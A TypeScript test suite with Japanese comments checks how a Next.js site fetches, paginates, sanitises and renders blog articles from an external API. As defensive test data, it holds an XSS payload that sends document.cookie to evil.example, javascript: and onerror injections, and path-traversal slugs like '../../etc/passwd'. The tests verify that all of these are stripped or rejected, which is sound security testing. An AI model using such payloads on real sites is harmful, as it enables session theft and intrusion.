import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';

/**
 * /blog をサーバー側で描く、その中身の検査。
 *
 * これまで /blog は向こうの script 札1本だけで、こちらのHTMLには
 * 記事の文字が1文字も入っていなかった（実測 146文字）。
 * 検索の評価は文字の載っているページに付くので、書いた記事は
 * すべて larubot.tokyo の資産になっていた。
 *
 * ここで確かめること。
 *   ・よその本文を、そのままHTMLとして出していないか
 *   ・向こうが遅い・変な形を返した日に、こちらのページが落ちないか
 *   ・記事が0件のとき、中身の無いページを検索側へ出していないか
 */

const read = (path: string) => fs.readFileSync(new URL(`../${path}`, import.meta.url), 'utf8');

process.env.NEXT_PUBLIC_LARUBOT_PUBLIC_ID = '501609c7-23e3-4d03-be1f-f9699dd2842e';
process.env.LARUBOT_API_URL = 'https://larubot.example';

const { listArticles, getArticle, isValidSlug, readArticle, keepStaleWhenUnreachable, LaruseoUnreachableError, listArticlePage, listAllArticles, ARTICLE_PAGE_SIZE } = await import('../lib/laruseo-articles');

const real = globalThis.fetch;
/** 次の1回の fetch をこの応答に差し替える。URLも覚えておく。 */
function stub(handler: (url: string) => { status?: number; body?: unknown } | Promise<never>) {
  const seen: string[] = [];
  globalThis.fetch = (async (input: RequestInfo | URL) => {
    const url = String(input);
    seen.push(url);
    const r = await handler(url);
    return {
      ok: (r.status ?? 200) < 400,
      status: r.status ?? 200,
      json: async () => r.body,
    } as Response;
  }) as typeof fetch;
  return seen;
}
test.afterEach(() => { globalThis.fetch = real; });

/* ── 取ってくる ────────────────────────────────── */

test('一覧: 認証不要の公開口を、設置IDつきで叩く', async () => {
  const seen = stub(() => ({ body: { success: true, articles: [], has_more: false } }));
  const list = await listArticles({ limit: 24 });
  assert.equal(seen.length, 1);
  assert.match(seen[0], /^https:\/\/larubot\.example\/api\/seo\/public\/501609c7-23e3-4d03-be1f-f9699dd2842e\/articles\?limit=24&page=1$/);
  // 0件は「取れなかった」ではない。呼ぶ側が文言を書き分けられるように区別する。
  assert.deepEqual(list, { articles: [], hasMore: false, ok: true, reason: null });
});

test('向こうが落ちている日に、こちらのページを道連れにしない', async () => {
  stub(() => Promise.reject(new Error('timeout')));
  const list = await listArticles();
  assert.equal(list.ok, false, '例外を上へ投げるとページ全体が500になる');
  assert.equal(list.reason, 'unreachable');
  assert.deepEqual(list.articles, []);

  stub(() => ({ status: 502, body: null }));
  assert.equal((await listArticles()).ok, false);
  assert.equal(await getArticle('x'), null);
});

test('返ってきた形を信じない: 欠けた行・壊れた行は落とす', async () => {
  stub(() => ({
    body: {
      articles: [
        { slug: 'ok-1', title: '正しい行', meta_description: '説明', published_date: '2026-09-01T00:00:00Z' },
        { slug: '../../etc/passwd', title: '経路を抜ける' },
        { slug: 'no-title', title: '   ' },
        { title: 'slugが無い' },
        'これは行ですらない',
        { slug: 'ok-2', title: 'サムネが http', thumbnail_url: 'http://example.com/a.png' },
      ],
      has_more: true,
    },
  }));
  const { articles, hasMore } = await listArticles();
  assert.deepEqual(articles.map(a => a.slug), ['ok-1', 'ok-2']);
  assert.equal(hasMore, true);
  // http の絵は出さない。鍵付きのページに混ぜると、鍵が外れる。
  assert.equal(articles[1].thumbnailUrl, null);
  assert.equal(articles[0].publishedAt, '2026-09-01T00:00:00.000Z');
});

test('日付が読めないとき、いまの時刻で埋めない', async () => {
  stub(() => ({ body: { articles: [{ slug: 'a', title: 'T', published_date: 'あとで' }] } }));
  const { articles } = await listArticles();
  assert.equal(articles[0].publishedAt, null, 'いまの時刻を入れると、古い記事が新着に化ける');
});

test('slug は経路を抜けられない形だけ通す', () => {
  for (const ok of ['hello-world', 'a', 'a.b-c_d', 'A1']) assert.ok(isValidSlug(ok), ok);
  for (const ng of ['../x', 'a/b', '..', '.hidden', '', 'a b', 'あ', 'a?b=1', 'x'.repeat(201)]) {
    assert.ok(!isValidSlug(ng), ng);
  }
});

/* ── 本文 ─────────────────────────────────────── */

const article = (content: string, extra: Record<string, unknown> = {}) => ({
  body: { success: true, article: { slug: 'post-1', title: '題', content, content_format: 'html', ...extra } },
});

test('本文は、よそのHTMLとして必ず除菌してから出す', async () => {
  stub(() => article(
    '<h2>見出し</h2><p>本文</p>'
    + '<script>fetch("https://evil.example?c="+document.cookie)</script>'
    + '<img src="https://ok.example/a.png" alt="絵" onerror="alert(1)">'
    + '<img src="http://plain.example/b.png" alt="素のhttp">'
    + '<a href="javascript:alert(1)">押すと動く</a>'
    + '<a href="https://ok.example" target="_blank">よそ</a>'
    + '<iframe src="https://evil.example"></iframe>',
  ));
  const a = await getArticle('post-1');
  assert.ok(a);
  const html = a.html;

  assert.match(html, /<h2>見出し<\/h2>/);
  assert.match(html, /<p>本文<\/p>/);

  // 動くものを1つも残さない
  assert.doesNotMatch(html, /<script/i);
  assert.doesNotMatch(html, /<iframe/i);
  assert.doesNotMatch(html, /onerror/i);
  assert.doesNotMatch(html, /javascript:/i);
  assert.doesNotMatch(html, /document\.cookie/, 'script の中身まで消す');

  // https の絵だけ残し、http は落とす
  assert.match(html, /<img src="https:\/\/ok\.example\/a\.png" alt="絵" loading="lazy" decoding="async">/);
  assert.doesNotMatch(html, /plain\.example/);
  assert.match(html, /alt="素のhttp"/, '絵は落としても、そこに何かがあったことは残す');

  // 別タブへ出すリンクには、必ず rel を付ける
  assert.match(html, /<a href="https:\/\/ok\.example" target="_blank" rel="noopener noreferrer">/);
});

test('html 以外の形式で来たら、HTMLとして解釈しない', async () => {
  stub(() => article('# 見出し <b>太字</b>', { content_format: 'markdown' }));
  const a = await getArticle('post-1');
  assert.ok(a);
  assert.match(a.html, /&lt;b&gt;/, '素の文字として出す');
  assert.doesNotMatch(a.html, /<b>/);
});

test('本文が空の記事は、ページを作らない', async () => {
  stub(() => article(''));
  assert.equal(await getArticle('post-1'), null);
  stub(() => ({ body: { success: false } }));
  assert.equal(await getArticle('post-1'), null);
});

test('「無い」と「届かない」を分ける（届かないときに、ある記事を 404 として作り置かないため）', async () => {
  // 2026-12-25：本番と同じ組み立てで、larubot が落ちている間の作り直しが、記事を 404・一覧を空（noindex）にして作り置くことを確かめた
  stub(() => ({ status: 404, body: null }));
  assert.deepEqual(await readArticle('post-1'), { kind: 'missing' });
  for (const status of [500, 502, 503, 429]) {
    stub(() => ({ status, body: null }));
    assert.deepEqual(await readArticle('post-1'), { kind: 'unreachable' }, String(status));
  }
  stub(() => Promise.reject(new Error('timeout')));
  assert.deepEqual(await readArticle('post-1'), { kind: 'unreachable' });
  stub(() => ({ body: 'こわれた答え' }));
  assert.deepEqual(await readArticle('post-1'), { kind: 'unreachable' }, '読めない答えは、無いとは言い切れない');
  stub(() => ({ body: { success: false } }));
  assert.deepEqual(await readArticle('post-1'), { kind: 'missing' }, '向こうが、記事は無いと答えた');
  stub(() => article('<p>本文</p>'));
  const ok = await readArticle('post-1');
  assert.equal(ok.kind, 'ok');
  // 形の合わない slug は、取りに行かずに「無い」
  const seen = stub(() => ({ body: {} }));
  assert.deepEqual(await readArticle('../../admin'), { kind: 'missing' });
  assert.equal(seen.length, 0);
});

test('届かないとき：本番のサーバーでは投げて、前に作れたページを残す。組み立て・開発・試験では投げない', () => {
  assert.throws(() => keepStaleWhenUnreachable(true, { NODE_ENV: 'production' }), LaruseoUnreachableError);
  assert.throws(() => keepStaleWhenUnreachable(true, { NODE_ENV: 'production', NEXT_PHASE: 'phase-production-server' }), LaruseoUnreachableError);
  // 組み立てのとき（next build）：larubot が落ちている日に、配備そのものを止めない
  assert.doesNotThrow(() => keepStaleWhenUnreachable(true, { NODE_ENV: 'production', NEXT_PHASE: 'phase-production-build' }));
  assert.doesNotThrow(() => keepStaleWhenUnreachable(true, { NODE_ENV: 'development' }));
  assert.doesNotThrow(() => keepStaleWhenUnreachable(true, {}));
  assert.doesNotThrow(() => keepStaleWhenUnreachable(false, { NODE_ENV: 'production' }));
});

test('ページ：一覧・記事・サイトマップは、届かないときに前のものを残す', () => {
  const list = fs.readFileSync(new URL('../app/blog/list.tsx', import.meta.url), 'utf8');
  const first = fs.readFileSync(new URL('../app/blog/page.tsx', import.meta.url), 'utf8');
  const later = fs.readFileSync(new URL('../app/blog/page/[n]/page.tsx', import.meta.url), 'utf8');
  const one = fs.readFileSync(new URL('../app/blog/[slug]/page.tsx', import.meta.url), 'utf8');
  const map = fs.readFileSync(new URL('../app/sitemap.ts', import.meta.url), 'utf8');
  // 一覧：読む所は 1 つ（loadBlogPage）。そこで、届かない・次のページを確かめられなかった、のどちらでも前のページを残す
  assert.match(list, /keepStaleWhenUnreachable\(data\.reason === 'unreachable' \|\| data\.nextUnknown\)/);
  for (const [name, src] of [['1 ページ目', first], ['2 ページ目から', later]] as const) {
    assert.match(src, /await loadBlogPage\(/, name);
    assert.doesNotMatch(src, /listArticlePage\(|listArticles\(/, `${name}：じかに読まない（届かないときの扱いが抜ける）`);
  }
  assert.match(one, /keepStaleWhenUnreachable\(r\.kind === 'unreachable'\)/);
  assert.doesNotMatch(one, /await getArticle\(/, '記事のページは、ある・無い・届かないを分けて読む（readArticle）');
  assert.match(map, /keepStaleWhenUnreachable\(reason === 'unreachable' \|\| !complete\)/);
});

/* ── 一覧のページ送り ────────────────────────────── */

/** 一覧の口の替え玉：total 本の記事を、1 回に cap 件まで（larubot と同じく、頼んだ数が多くても cap まで） */
function listStub(total: number, o: { cap?: number; hasMore?: 'right' | 'never'; failPage?: number } = {}) {
  const cap = o.cap ?? 24;
  return stub((url) => {
    const u = new URL(url);
    const limit = Math.min(cap, Number(u.searchParams.get('limit')));
    const page = Number(u.searchParams.get('page'));
    if (o.failPage === page) return { status: 503, body: null };
    const from = (page - 1) * limit;
    const rows = Array.from({ length: Math.max(0, Math.min(limit, total - from)) }, (_, i) => ({ slug: `post-${from + i + 1}`, title: `記事 ${from + i + 1}` }));
    return { body: { success: true, articles: rows, has_more: o.hasMore === 'never' ? false : from + rows.length < total } };
  });
}

test('一覧は、どこでも 24 件ずつ読む（larubot の一覧の口は、頼んだ数が多くても 24 件まで）', async () => {
  assert.equal(ARTICLE_PAGE_SIZE, 24);
  const seen = listStub(30);
  const p1 = await listArticlePage(1);
  assert.match(seen[0], /articles\?limit=24&page=1$/);
  assert.equal(p1.articles.length, 24);
  assert.deepEqual([p1.page, p1.hasNext, p1.nextUnknown, p1.ok], [1, true, false, true]);
  assert.equal(seen.length, 1, '続きがあると分かっているときは、次のページを覗かない');
  const p2 = await listArticlePage(2);
  assert.equal(p2.articles.length, 6);
  assert.equal(p2.articles[0].slug, 'post-25');
  assert.deepEqual([p2.page, p2.hasNext, p2.nextUnknown], [2, false, false]);
  // 最後のページより先：0 件（ページ側で 404 にする）
  const p3 = await listArticlePage(3);
  assert.deepEqual([p3.ok, p3.articles.length, p3.hasNext], [true, 0, false]);
});

test('「続きがある」が偽でも、ページが満杯なら、次のページを 1 回だけ覗く', async () => {
  // 向こうの「続きがある」が当てにならなくても、前の記事への道を失わない
  let seen = listStub(30, { hasMore: 'never' });
  const p1 = await listArticlePage(1);
  assert.equal(p1.hasNext, true);
  assert.equal(seen.length, 2);
  assert.match(seen[1], /limit=24&page=2$/);
  // ちょうど 24 本：覗いて、無いと分かる
  seen = listStub(24);
  const exact = await listArticlePage(1);
  assert.deepEqual([exact.articles.length, exact.hasNext, exact.nextUnknown], [24, false, false]);
  assert.equal(seen.length, 2);
  // 満杯でないなら、覗かない
  seen = listStub(5);
  assert.equal((await listArticlePage(1)).hasNext, false);
  assert.equal(seen.length, 1);
  // 覗いた先に届かなかった：分からない、と返す（本番では、前に作れたページを残す）
  listStub(30, { hasMore: 'never', failPage: 2 });
  const unknown = await listArticlePage(1);
  assert.deepEqual([unknown.ok, unknown.articles.length, unknown.hasNext, unknown.nextUnknown], [true, 24, false, true]);
  // そのページ自体に届かなかった
  listStub(30, { failPage: 1 });
  const down = await listArticlePage(1);
  assert.deepEqual([down.ok, down.reason, down.hasNext, down.nextUnknown], [false, 'unreachable', false, false]);
});

test('サイトマップ用：公開している記事の全部を、ページを順に読んで集める', async () => {
  let seen = listStub(53);
  let all = await listAllArticles();
  assert.deepEqual([all.ok, all.complete, all.articles.length], [true, true, 53]);
  assert.equal(seen.length, 3);
  assert.equal(all.articles[52].slug, 'post-53');
  // 「続きがある」が偽でも、満杯のあいだは読み進める（空のページで止まる）
  seen = listStub(48, { hasMore: 'never' });
  all = await listAllArticles();
  assert.deepEqual([all.complete, all.articles.length], [true, 48]);
  assert.equal(seen.length, 3, '2 ページとも満杯なので、3 ページ目（0 件）まで読んで止まる');
  // 0 本
  listStub(0);
  all = await listAllArticles();
  assert.deepEqual([all.ok, all.complete, all.articles.length], [true, true, 0]);
  // 1 ページ目から届かない：0 件・届かない
  listStub(53, { failPage: 1 });
  all = await listAllArticles();
  assert.deepEqual([all.ok, all.reason, all.complete, all.articles.length], [false, 'unreachable', false, 0]);
  // 途中から届かない：読めた分だけ・終わっていない（本番では、前に作れたサイトマップを残す）
  listStub(53, { failPage: 2 });
  all = await listAllArticles();
  assert.deepEqual([all.ok, all.complete, all.articles.length], [true, false, 24]);
});

test('サイトマップ用：読んでいる間に記事が増えて、同じ記事が次のページにも出たら、1 回だけ数える', async () => {
  // 1 ページ目を読んだあとに新しい記事が 1 本出ると、全体が 1 つ後ろへずれて、24 本目が 2 ページ目の頭にも出る
  let shifted = false;
  stub((url) => {
    const page = Number(new URL(url).searchParams.get('page'));
    const total = shifted ? 31 : 30;
    const offset = shifted ? 1 : 0;   // ずれたあとは、番号が 1 つ後ろへ
    const from = (page - 1) * 24;
    const rows = Array.from({ length: Math.max(0, Math.min(24, total - from)) }, (_, i) => ({ slug: `post-${from + i + 1 - offset}`, title: `記事 ${from + i + 1 - offset}` }));
    if (page === 1) shifted = true;
    return { body: { success: true, articles: rows, has_more: from + rows.length < total } };
  });
  const all = await listAllArticles();
  const slugs = all.articles.map((a) => a.slug);
  assert.equal(new Set(slugs).size, slugs.length, '同じ slug を 2 回載せない');
  assert.equal(slugs.length, 30);
});

test('ページ送り：2 ページ目からの URL・1 ページ目へ戻す・無いページ', () => {
  const list = fs.readFileSync(new URL('../app/blog/list.tsx', import.meta.url), 'utf8');
  const later = fs.readFileSync(new URL('../app/blog/page/[n]/page.tsx', import.meta.url), 'utf8');
  assert.match(list, /page > 1 \? `\/blog\/page\/\$\{page\}` : '\/blog'/, '1 ページ目の URL は /blog だけ');
  assert.match(list, /rel="prev"/); assert.match(list, /rel="next"/);
  assert.match(list, /\{\(page > 1 \|\| hasNext\) && \(/, '続きが無い 1 ページ目には、ページ送りを出さない');
  assert.match(list, /alternates: \{ canonical: url \}/, 'ページごとに、自分の URL を正規にする');
  assert.match(later, /if \(n === 1\) permanentRedirect\('\/blog'\)/, '/blog/page/1 は /blog へ');
  assert.match(later, /\^\[1-9\]\\d\{0,2\}\$/, '頭に 0 の付く数・小数・文字は、無いページ');
  assert.match(later, /if \(data\.articles\.length === 0 && data\.reason !== 'unreachable'\) notFound\(\)/, '最後のページより先は 404');
  assert.match(later, /generateStaticParams\(\): \{ n: string \}\[\] \{\s+return \[\];/, '組み立てのときは作らず、開かれたときに作る');
});

test('経路を抜ける slug では、そもそも取りに行かない', async () => {
  const seen = stub(() => ({ body: {} }));
  assert.equal(await getArticle('../../admin'), null);
  assert.equal(seen.length, 0);
});

/* ── ページ側 ─────────────────────────────────── */

test('/blog は向こうの script 札をやめ、サーバー側で記事を取る', () => {
  // 一覧の中身は list.tsx（1 ページ目と、2 ページ目からで同じもの）
  const page = read('app/blog/page.tsx') + read('app/blog/list.tsx');
  assert.match(page, /await listArticlePage\(/);
  assert.doesNotMatch(page, /LaruSeoBlog|blog\.js/, 'ブラウザで描くと、こちらのHTMLに文字が載らない');
  assert.ok(!fs.existsSync(new URL('../components/LaruSeoBlog.tsx', import.meta.url)));
});

test('記事が0件のあいだは、検索側へ出さない', () => {
  const page = read('app/blog/list.tsx');
  assert.match(page, /robots: empty \? \{ index: false, follow: true \} : undefined/);
  assert.match(page, /記事はまだありません/);
  assert.match(page, /reason === 'unreachable'/, '0件と、取れなかったを書き分ける');
  assert.match(page, /記事をいま読み込めませんでした/);
  // 待っても増えないときに「しばらく経ってから」と書かない。
  assert.doesNotMatch(page, /!ok/);

  const sitemap = read('app/sitemap.ts');
  assert.match(sitemap, /articles\.length/, '0件のブログを sitemap に載せない');
  assert.match(sitemap, /\$\{base\}\/blog\/\$\{a\.slug\}/);
});

test('記事ページは、除菌済みの文字列だけを描く', () => {
  const page = read('app/blog/[slug]/page.tsx');
  // dangerouslySetInnerHTML に入るのは article.html（getArticle が除菌したもの）だけ。
  const injected = [...page.matchAll(/dangerouslySetInnerHTML=\{\{ __html: ([^}]+) \}\}/g)].map(m => m[1].trim());
  assert.ok(injected.length > 0);
  for (const expr of injected) {
    assert.ok(
      // phraseHtml は、見出しに折り返しの印を入れるだけ（文字も札も増やさない。tests/phrase.test.ts）
      expr === 'phraseHtml(article.html)' || expr.startsWith('jsonForScript('),
      `生のHTMLを直接描いている: ${expr}`,
    );
  }
  assert.match(page, /canonical: url/);
  assert.match(page, /'@type': 'BlogPosting'/);
  assert.match(page, /notFound\(\)/, '無い記事で空のページを出さない');
});
